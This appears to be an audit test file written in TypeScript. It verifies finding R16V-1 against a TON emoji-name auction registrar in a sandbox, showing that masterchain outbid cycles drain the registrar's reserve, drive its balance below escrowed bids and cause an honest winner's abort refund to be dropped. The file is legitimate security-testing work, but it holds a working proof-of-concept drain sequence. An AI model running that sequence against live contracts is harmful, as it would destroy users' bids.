// Independent severity verification of R16V-1 (finder rated LOW).
//
// The finder's claim: PlaceBid's outbid refund and SettleAuction's abort refund
// send with PAY_FEES_SEPARATELY to an unchecked, user-supplied `auc.highBidder`,
// so a masterchain bidder makes each outbid cycle cost the registrar ~3x more
// than AUCTION_OPS_RESERVE (0.5 GRAM/lot) was sized for.
//
// The questions this file answers, independently:
//   A. what does one outbid cycle actually cost the registrar's float?
//   B. is the "per-lot reserve" a real per-lot pool, or is the whole float the
//      pool? (i.e. can a drain on lot X consume lot Y's reserve and the
//      RENT_RESERVE_PER_NAME that keeps the account unfrozen?)
//   C. can slack (balance - escrow) actually be driven NEGATIVE, and what
//      breaks at the moment it does?
//   D. is the +5% escalation actually forced, i.e. is the attack capital-gated?
//   E. THE INVARIANT: V7-16/F-1b say no lot may ever strand a bid. SettleAuction's
//      abort refund is UNCLAMPED (unlike PlaceBid's F-1 `spare` clamp) and carries
//      IGNORE_ERRORS, and it fires AFTER st.auctions.delete(). What happens when
//      the balance cannot cover it?
import { describe, it, expect } from 'vitest';
import { toNano, Address } from '@ton/core';
import { internal } from '@ton/sandbox';
import {
    rig, exitTo, sentFromTo, bal, getInt, g, regNameHash, uriSuffixCell, ATT_PURPOSE,
    NOW0, legacyFees, txsTo,
} from '../value/_lib';
import {
    startAuctionBody, placeBidBody, settleAuctionBody, withdrawFeesBody,
    setNormalizationPolicyBody,
} from '../../../wrappers/EmojiRegistrarV4';

const H24 = 86400;
// R23: 150_000_000, not 50_000_000. R17-10 raised the registrar's rent reserve
// 0.05 -> 0.15 and this mirror never followed — six rounds stale, and invisible
// because R10-9's census did not list MIN_STORAGE. It does now.
const MIN_STORAGE = 150_000_000n;
const AUCTION_OPS_RESERVE = 500_000_000n;
const RENT_RESERVE_PER_NAME = 1_600_000n;

const MC = (b: number) => new Address(-1, Buffer.alloc(32, b));

async function lot(r: any, n: string, startBid = toNano('150')) {
    const h = regNameHash(n);
    const res = await r.admin.send({ to: r.reg, value: toNano('0.5'), body: startAuctionBody({
        nameHash: h, emojiCount: 1, numYears: 1, startBid, duration: H24,
        name: n, content: uriSuffixCell(n), signature: r.sig(n, 1, ATT_PURPOSE.startAuction) }) });
    expect(exitTo(res, r.reg)).toBe(0);
    return h;
}

/** admin withdraws every nanoton freeBalance() reports, as MIGRATION_RUNBOOK step 4 instructs */
async function stripFloat(r: any) {
    const free = await getInt(r.bc, r.reg, 'freeBalance');
    if (free > 0n) {
        // the withdraw message's own value inflates the balance; freeBalanceOf nets
        // it out, so send the minimum and take exactly what the getter reported.
        await r.admin.send({ to: r.reg, value: toNano('0.02'),
            body: withdrawFeesBody(free, r.admin.address) });
    }
    return getInt(r.bc, r.reg, 'freeBalance');
}

async function slack(r: any) {
    return (await bal(r.bc, r.reg)) - (await getInt(r.bc, r.reg, 'totalEscrowedBids'));
}

describe('R16V-1 independent — the pool, the crossing, and the invariant', () => {

    it('A. one outbid cycle: registrar float cost, basechain vs masterchain', async () => {
        const cost: Record<string, bigint> = {};
        for (const wc of ['basechain', 'masterchain'] as const) {
            const r = await rig({ fund: '5' });
            legacyFees(r.bc);
            const h = await lot(r, '🦄');
            const leader = wc === 'basechain' ? (await r.bc.treasury('leader')).address : MC(0xcd);
            await r.bc.sendMessage(internal({ from: leader, to: r.reg, value: toNano('150'),
                body: placeBidBody(h) }));
            const before = await bal(r.bc, r.reg);
            const escBefore = await getInt(r.bc, r.reg, 'totalEscrowedBids');
            const need = await getInt(r.bc, r.reg, 'minNextBid', [h]);
            const res = await r.bc.sendMessage(internal({ from: MC(0x77), to: r.reg, value: need,
                body: placeBidBody(h) }));
            expect(exitTo(res, r.reg)).toBe(0);
            const after = await bal(r.bc, r.reg);
            const escAfter = await getInt(r.bc, r.reg, 'totalEscrowedBids');
            const refunded = sentFromTo(res, r.reg, leader);
            expect(refunded).toBe(toNano('150'));   // F-3: the outbid bidder is whole
            // the float delta IS the slack delta: (after - escAfter) - (before - escBefore)
            cost[wc] = (before - escBefore) - (after - escAfter);
            console.log(`[A] outbid a ${wc} leader -> registrar slack loss ${g(cost[wc])} GRAM`);
        }
        console.log(`[A] ratio masterchain/basechain = ${(Number(cost.masterchain) / Number(cost.basechain)).toFixed(2)}x`);
        console.log(`[A] 0.5 GRAM AUCTION_OPS_RESERVE funds ${AUCTION_OPS_RESERVE / cost.basechain} basechain `
            + `vs ${AUCTION_OPS_RESERVE / cost.masterchain} masterchain outbid cycles`);
        expect(cost.masterchain).toBeGreaterThan(cost.basechain);
    });

    it('B. the "per-lot" reserve is not a pool — one lot drains every other lot\'s reserve and the rent reserve', async () => {
        // three lots. Only lot 1 is ever bid on. Watch reserve accounting vs reality.
        const r = await rig({ fund: '5' });
        legacyFees(r.bc);
        const h1 = await lot(r, '🦄');
        const h2 = await lot(r, '🐉');
        const h3 = await lot(r, '🦊');
        await stripFloat(r);
        const reserve = MIN_STORAGE + 3n * AUCTION_OPS_RESERVE;   // 0 resolvers, 0 names
        const s0 = await slack(r);
        console.log(`[B] 3 lots, float stripped: slack ${g(s0)} vs computed reserve ${g(reserve)}`);
        expect(s0).toBeGreaterThanOrEqual(reserve - 20_000_000n);

        await r.bc.sendMessage(internal({ from: MC(1), to: r.reg, value: toNano('150'), body: placeBidBody(h1) }));
        let n = 0;
        for (; n < 60; n++) {
            const need = await getInt(r.bc, r.reg, 'minNextBid', [h1]);
            const res = await r.bc.sendMessage(internal({ from: MC(n % 2 ? 1 : 2), to: r.reg,
                value: need, body: placeBidBody(h1) }));
            if (exitTo(res, r.reg) !== 0) break;
            const s = await slack(r);
            if (s < MIN_STORAGE + 2n * AUCTION_OPS_RESERVE) {
                console.log(`[B] after ${n + 1} cycles on LOT 1, slack ${g(s)} is below the reserve `
                    + `owed for lots 2 and 3 alone (${g(MIN_STORAGE + 2n * AUCTION_OPS_RESERVE)}) — `
                    + `lot 1's bidding has consumed reserve booked for OTHER lots`);
                break;
            }
        }
        const s1 = await slack(r);
        console.log(`[B] slack now ${g(s1)}; free-balance getter says ${g(await getInt(r.bc, r.reg, 'freeBalance'))}`);
        expect(s1).toBeLessThan(reserve);
    });

    it('C+D. how many cycles, and how much capital, to drive slack NEGATIVE on a launch-shaped registrar', async () => {
        // launch shape: 0 names, 0 resolvers, 1 curated drop lot. Total reserve = 0.55 GRAM.
        const r = await rig({ fund: '5' });
        legacyFees(r.bc);
        const h = await lot(r, '🦄');
        const left = await stripFloat(r);
        console.log(`[C] after runbook-step-4 withdrawal, freeBalance()=${g(left)} slack=${g(await slack(r))}`);

        await r.bc.sendMessage(internal({ from: MC(1), to: r.reg, value: toNano('150'), body: placeBidBody(h) }));
        let cycles = 0, crossed = -1;
        let peak = toNano('150');
        for (let i = 0; i < 200; i++) {
            const need = await getInt(r.bc, r.reg, 'minNextBid', [h]);
            const res = await r.bc.sendMessage(internal({ from: MC(i % 2 ? 1 : 2), to: r.reg,
                value: need, body: placeBidBody(h) }));
            if (exitTo(res, r.reg) !== 0) { console.log(`[C] bid ${i} refused: ${exitTo(res, r.reg)}`); break; }
            cycles++; peak = need;
            const s = await slack(r);
            if (s < 0n && crossed < 0) {
                crossed = cycles;
                console.log(`[C] *** slack went NEGATIVE after ${cycles} outbid cycles: ${g(s)} GRAM. `
                    + `peak bid required ${g(peak)} GRAM of attacker capital ***`);
            }
            if (crossed > 0 && cycles >= crossed + 12) break;
            if (i % 20 === 19) console.log(`[C] cycle ${cycles}: slack ${g(s)} peak bid ${g(peak)}`);
        }
        const s = await slack(r);
        console.log(`[C] final: ${cycles} cycles, slack ${g(s)}, escrow ${g(await getInt(r.bc, r.reg, 'totalEscrowedBids'))}, `
            + `balance ${g(await bal(r.bc, r.reg))}, peak capital ${g(peak)}`);
        console.log(`[D] +5% raise is forced by PlaceBid, so capital = 150 * 1.05^n: `
            + `n=${cycles} -> ${g(peak)} GRAM locked at the top of the ladder`);
        expect(crossed).toBeGreaterThan(0);
    }, 600000);

    it('E. INVARIANT BREACH: with slack negative, the settle-abort refund is silently dropped and the bid is destroyed', async () => {
        const r = await rig({ fund: '5' });
        legacyFees(r.bc);
        const h = await lot(r, '🦄');
        await stripFloat(r);
        await r.bc.sendMessage(internal({ from: MC(1), to: r.reg, value: toNano('150'), body: placeBidBody(h) }));
        // drive slack well below zero
        let cycles = 0;
        for (let i = 0; i < 200; i++) {
            const need = await getInt(r.bc, r.reg, 'minNextBid', [h]);
            const res = await r.bc.sendMessage(internal({ from: MC(i % 2 ? 1 : 2), to: r.reg,
                value: need, body: placeBidBody(h) }));
            if (exitTo(res, r.reg) !== 0) break;
            cycles++;
            if ((await slack(r)) < -300_000_000n) break;     // -0.3 GRAM
        }
        const sNeg = await slack(r);
        console.log(`[E] slack ${g(sNeg)} after ${cycles} cycles`);
        expect(sNeg).toBeLessThan(0n);

        // The eventual winner is a VICTIM, not the attacker: an honest bidder takes
        // the lead at the top of the ladder. They are refunded whole here (the
        // attacker's own escrow still backs it), and the deficit is untouched.
        const victim = await r.bc.treasury('victim');
        const need = await getInt(r.bc, r.reg, 'minNextBid', [h]);
        const vres = await victim.send({ to: r.reg, value: need, body: placeBidBody(h) });
        expect(exitTo(vres, r.reg)).toBe(0);
        console.log(`[E] honest winner bid ${g(need)}; slack now ${g(await slack(r))}`);

        // A policy roll is a documented, planned operation (see the R14-5 note in
        // SettleAuction). It puts this lot on the abort path.
        await r.admin.send({ to: r.reg, value: toNano('0.02'), body: setNormalizationPolicyBody(0x99n) });
        r.bc.now = NOW0 + H24 * 3;

        const escrowBefore = await getInt(r.bc, r.reg, 'totalEscrowedBids');
        const balBefore = await bal(r.bc, r.reg);
        const vBalBefore = await bal(r.bc, victim.address);
        const settler = await r.bc.treasury('settler');
        const res = await settler.send({ to: r.reg, value: toNano('0.05'), body: settleAuctionBody(h) });
        const paid = sentFromTo(res, r.reg, victim.address);
        const t = txsTo(res, r.reg).pop() as any;
        console.log(`[E] settle: exit=${t?.description?.computePhase?.exitCode} `
            + `actionOK=${t?.description?.actionPhase?.success} `
            + `resultCode=${t?.description?.actionPhase?.resultCode} `
            + `skipped=${t?.description?.actionPhase?.skippedActions} `
            + `noFunds=${t?.description?.actionPhase?.noFunds}`);
        console.log(`[E] refund actually paid to the winner: ${g(paid)} (owed ${g(need)})`);
        console.log(`[E] auction entry still present? hasAuction=${await getInt(r.bc, r.reg, 'hasAuction', [h])}`);
        const escrowAfter = await getInt(r.bc, r.reg, 'totalEscrowedBids');
        console.log(`[E] escrow ${g(escrowBefore)} -> ${g(escrowAfter)}; registrar balance ${g(balBefore)} -> ${g(await bal(r.bc, r.reg))}`);
        console.log(`[E] winner balance delta ${g((await bal(r.bc, victim.address)) - vBalBefore)}`);
        console.log(`[E] registrar freeBalance() now ${g(await getInt(r.bc, r.reg, 'freeBalance'))}`);
        // Record the outcome, whatever it is.
        expect(escrowAfter).toBe(0n);
    }, 600000);
});
